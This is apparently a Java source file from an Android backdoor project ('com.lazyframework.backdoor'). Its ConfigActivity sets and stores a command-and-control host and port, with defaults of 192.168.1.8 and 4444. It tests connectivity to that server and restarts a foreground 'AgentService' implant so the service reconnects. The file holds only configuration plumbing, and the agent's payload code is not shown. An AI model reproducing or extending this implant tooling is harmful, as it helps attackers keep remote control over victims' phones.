package com.lazyframework.backdoor;

import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.util.Log;
import android.view.View;
import android.widget.Button;
import android.widget.EditText;
import android.widget.TextView;
import android.widget.Toast;

import androidx.appcompat.app.AppCompatActivity;

import com.google.android.material.button.MaterialButton;
import com.google.android.material.textfield.TextInputEditText;
import com.google.android.material.textfield.TextInputLayout;

public class ConfigActivity extends AppCompatActivity {

    private static final String TAG = "ConfigActivity";
    private static final String PREFS_NAME = "LazyFramework";
    private static final String KEY_C2_HOST = "C2_HOST";
    private static final String KEY_C2_PORT = "C2_PORT";

    // UI Components
    private TextInputEditText etHost;
    private TextInputEditText etPort;
    private MaterialButton btnSave;
    private Button btnTestConnection;
    private TextView tvStatus;
    private TextView tvCurrentConfig;

    private SharedPreferences prefs;
    private Handler mainHandler;

    // Default values
    private static final String DEFAULT_HOST = "192.168.1.8";
    private static final int DEFAULT_PORT = 4444;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_config);

        mainHandler = new Handler(Looper.getMainLooper());

        // Initialize views
        initViews();

        // Load saved config
        loadConfig();

        // Setup listeners
        setupListeners();

        // Show current config
        updateStatusDisplay();

        Log.d(TAG, "✅ ConfigActivity created");
    }

    private void initViews() {
        etHost = findViewById(R.id.et_host);
        etPort = findViewById(R.id.et_port);
        btnSave = findViewById(R.id.btn_save);
        btnTestConnection = findViewById(R.id.btn_test_connection);
        tvStatus = findViewById(R.id.tv_status);
        tvCurrentConfig = findViewById(R.id.tv_current_config);

        // Set default values if empty
        if (etHost.getText() == null || etHost.getText().toString().isEmpty()) {
            etHost.setText(DEFAULT_HOST);
        }
        if (etPort.getText() == null || etPort.getText().toString().isEmpty()) {
            etPort.setText(String.valueOf(DEFAULT_PORT));
        }
    }

    private void loadConfig() {
        try {
            prefs = getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);

            String savedHost = prefs.getString(KEY_C2_HOST, DEFAULT_HOST);
            int savedPort = prefs.getInt(KEY_C2_PORT, DEFAULT_PORT);

            etHost.setText(savedHost);
            etPort.setText(String.valueOf(savedPort));

            Log.d(TAG, "📂 Loaded config: " + savedHost + ":" + savedPort);
        } catch (Exception e) {
            Log.e(TAG, "❌ Load config error: " + e.getMessage());
            Toast.makeText(this, "Error loading config: " + e.getMessage(), Toast.LENGTH_SHORT).show();
        }
    }

    private void setupListeners() {
        // Save button
        btnSave.setOnClickListener(v -> saveConfig());

        // Test connection button
        btnTestConnection.setOnClickListener(v -> testConnection());

        // Auto-save on text change (optional)
        // etHost.setOnFocusChangeListener((v, hasFocus) -> {
        //     if (!hasFocus) saveConfig();
        // });
    }

    private void saveConfig() {
        try {
            String host = etHost.getText().toString().trim();
            String portStr = etPort.getText().toString().trim();

            // Validation
            if (host.isEmpty()) {
                showStatus("❌ Host cannot be empty", false);
                etHost.requestFocus();
                return;
            }

            if (portStr.isEmpty()) {
                showStatus("❌ Port cannot be empty", false);
                etPort.requestFocus();
                return;
            }

            int port;
            try {
                port = Integer.parseInt(portStr);
                if (port < 1 || port > 65535) {
                    showStatus("❌ Port must be between 1-65535", false);
                    etPort.requestFocus();
                    return;
                }
            } catch (NumberFormatException e) {
                showStatus("❌ Invalid port number", false);
                etPort.requestFocus();
                return;
            }

            // Save to SharedPreferences
            SharedPreferences.Editor editor = prefs.edit();
            editor.putString(KEY_C2_HOST, host);
            editor.putInt(KEY_C2_PORT, port);
            editor.apply();

            // Also save to a separate file for backup
            saveConfigToFile(host, port);

            Log.d(TAG, "💾 Config saved: " + host + ":" + port);
            showStatus("✅ Configuration saved successfully!", true);

            // Update status display
            updateStatusDisplay();

            // Show toast
            Toast.makeText(this, "Config saved! Restarting service...", Toast.LENGTH_LONG).show();

            // Restart AgentService with new config
            restartAgentService(host, port);

        } catch (Exception e) {
            Log.e(TAG, "❌ Save config error: " + e.getMessage());
            showStatus("❌ Error: " + e.getMessage(), false);
            Toast.makeText(this, "Error: " + e.getMessage(), Toast.LENGTH_SHORT).show();
        }
    }

    private void saveConfigToFile(String host, int port) {
        try {
            // Save as JSON for backup
            String config = "{\"host\":\"" + host + "\",\"port\":" + port + "}";

            // Save to internal storage
            String filename = "c2_config.json";
            java.io.FileOutputStream fos = openFileOutput(filename, Context.MODE_PRIVATE);
            fos.write(config.getBytes());
            fos.close();

            Log.d(TAG, "💾 Config saved to file: " + filename);
        } catch (Exception e) {
            Log.e(TAG, "File save error: " + e.getMessage());
        }
    }

    private void restartAgentService(String host, int port) {
        try {
            // Stop existing service
            Intent stopIntent = new Intent(this, AgentService.class);
            stopService(stopIntent);

            // Small delay before starting
            mainHandler.postDelayed(() -> {
                try {
                    // Start with new config
                    Intent startIntent = new Intent(this, AgentService.class);
                    startIntent.putExtra("C2_HOST", host);
                    startIntent.putExtra("C2_PORT", port);
                    startIntent.putExtra("source", "ConfigActivity");

                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                        startForegroundService(startIntent);
                    } else {
                        startService(startIntent);
                    }

                    Log.d(TAG, "🔄 AgentService restarted with new config");
                    Toast.makeText(this, "Service restarted with new config", Toast.LENGTH_SHORT).show();

                } catch (Exception e) {
                    Log.e(TAG, "❌ Restart service error: " + e.getMessage());
                    Toast.makeText(this, "Error restarting service: " + e.getMessage(), Toast.LENGTH_SHORT).show();
                }
            }, 500);

        } catch (Exception e) {
            Log.e(TAG, "❌ Restart error: " + e.getMessage());
        }
    }

    private void testConnection() {
        String host = etHost.getText().toString().trim();
        String portStr = etPort.getText().toString().trim();

        if (host.isEmpty() || portStr.isEmpty()) {
            showStatus("❌ Please enter host and port first", false);
            return;
        }

        int port;
        try {
            port = Integer.parseInt(portStr);
        } catch (NumberFormatException e) {
            showStatus("❌ Invalid port number", false);
            return;
        }

        showStatus("⏳ Testing connection to " + host + ":" + port + "...", true);
        btnTestConnection.setEnabled(false);

        // Test in background thread
        new Thread(() -> {
            try {
                java.net.Socket socket = new java.net.Socket();
                socket.connect(new java.net.InetSocketAddress(host, port), 3000);
                socket.close();

                // Success
                mainHandler.post(() -> {
                    showStatus("✅ Connection successful! Server is reachable.", true);
                    btnTestConnection.setEnabled(true);
                    Toast.makeText(this, "✅ Connection successful!", Toast.LENGTH_SHORT).show();
                });

            } catch (Exception e) {
                // Failed
                mainHandler.post(() -> {
                    showStatus("❌ Connection failed: " + e.getMessage(), false);
                    btnTestConnection.setEnabled(true);
                    Toast.makeText(this, "❌ Connection failed: " + e.getMessage(), Toast.LENGTH_LONG).show();
                });
            }
        }).start();
    }

    private void updateStatusDisplay() {
        String host = prefs.getString(KEY_C2_HOST, DEFAULT_HOST);
        int port = prefs.getInt(KEY_C2_PORT, DEFAULT_PORT);

        String status = "Current Config: " + host + ":" + port;
        tvCurrentConfig.setText(status);
        tvCurrentConfig.setVisibility(View.VISIBLE);
    }

    private void showStatus(String message, boolean isSuccess) {
        tvStatus.setText(message);
        tvStatus.setVisibility(View.VISIBLE);

        if (isSuccess) {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                tvStatus.setTextColor(getColor(android.R.color.holo_green_light));
            }
        } else {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                tvStatus.setTextColor(getColor(android.R.color.holo_red_light));
            }
        }

        // Auto-hide after 10 seconds
        mainHandler.removeCallbacks(hideStatusRunnable);
        mainHandler.postDelayed(hideStatusRunnable, 10000);
    }

    private final Runnable hideStatusRunnable = () -> {
        if (tvStatus != null) {
            tvStatus.setVisibility(View.GONE);
        }
    };

    // ==================== GETTERS ====================

    public static String getC2Host(Context context) {
        SharedPreferences prefs = context.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
        return prefs.getString(KEY_C2_HOST, DEFAULT_HOST);
    }

    public static int getC2Port(Context context) {
        SharedPreferences prefs = context.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
        return prefs.getInt(KEY_C2_PORT, DEFAULT_PORT);
    }

    // ==================== LIFECYCLE ====================

    @Override
    protected void onDestroy() {
        super.onDestroy();
        mainHandler.removeCallbacks(hideStatusRunnable);
        Log.d(TAG, "ConfigActivity destroyed");
    }
}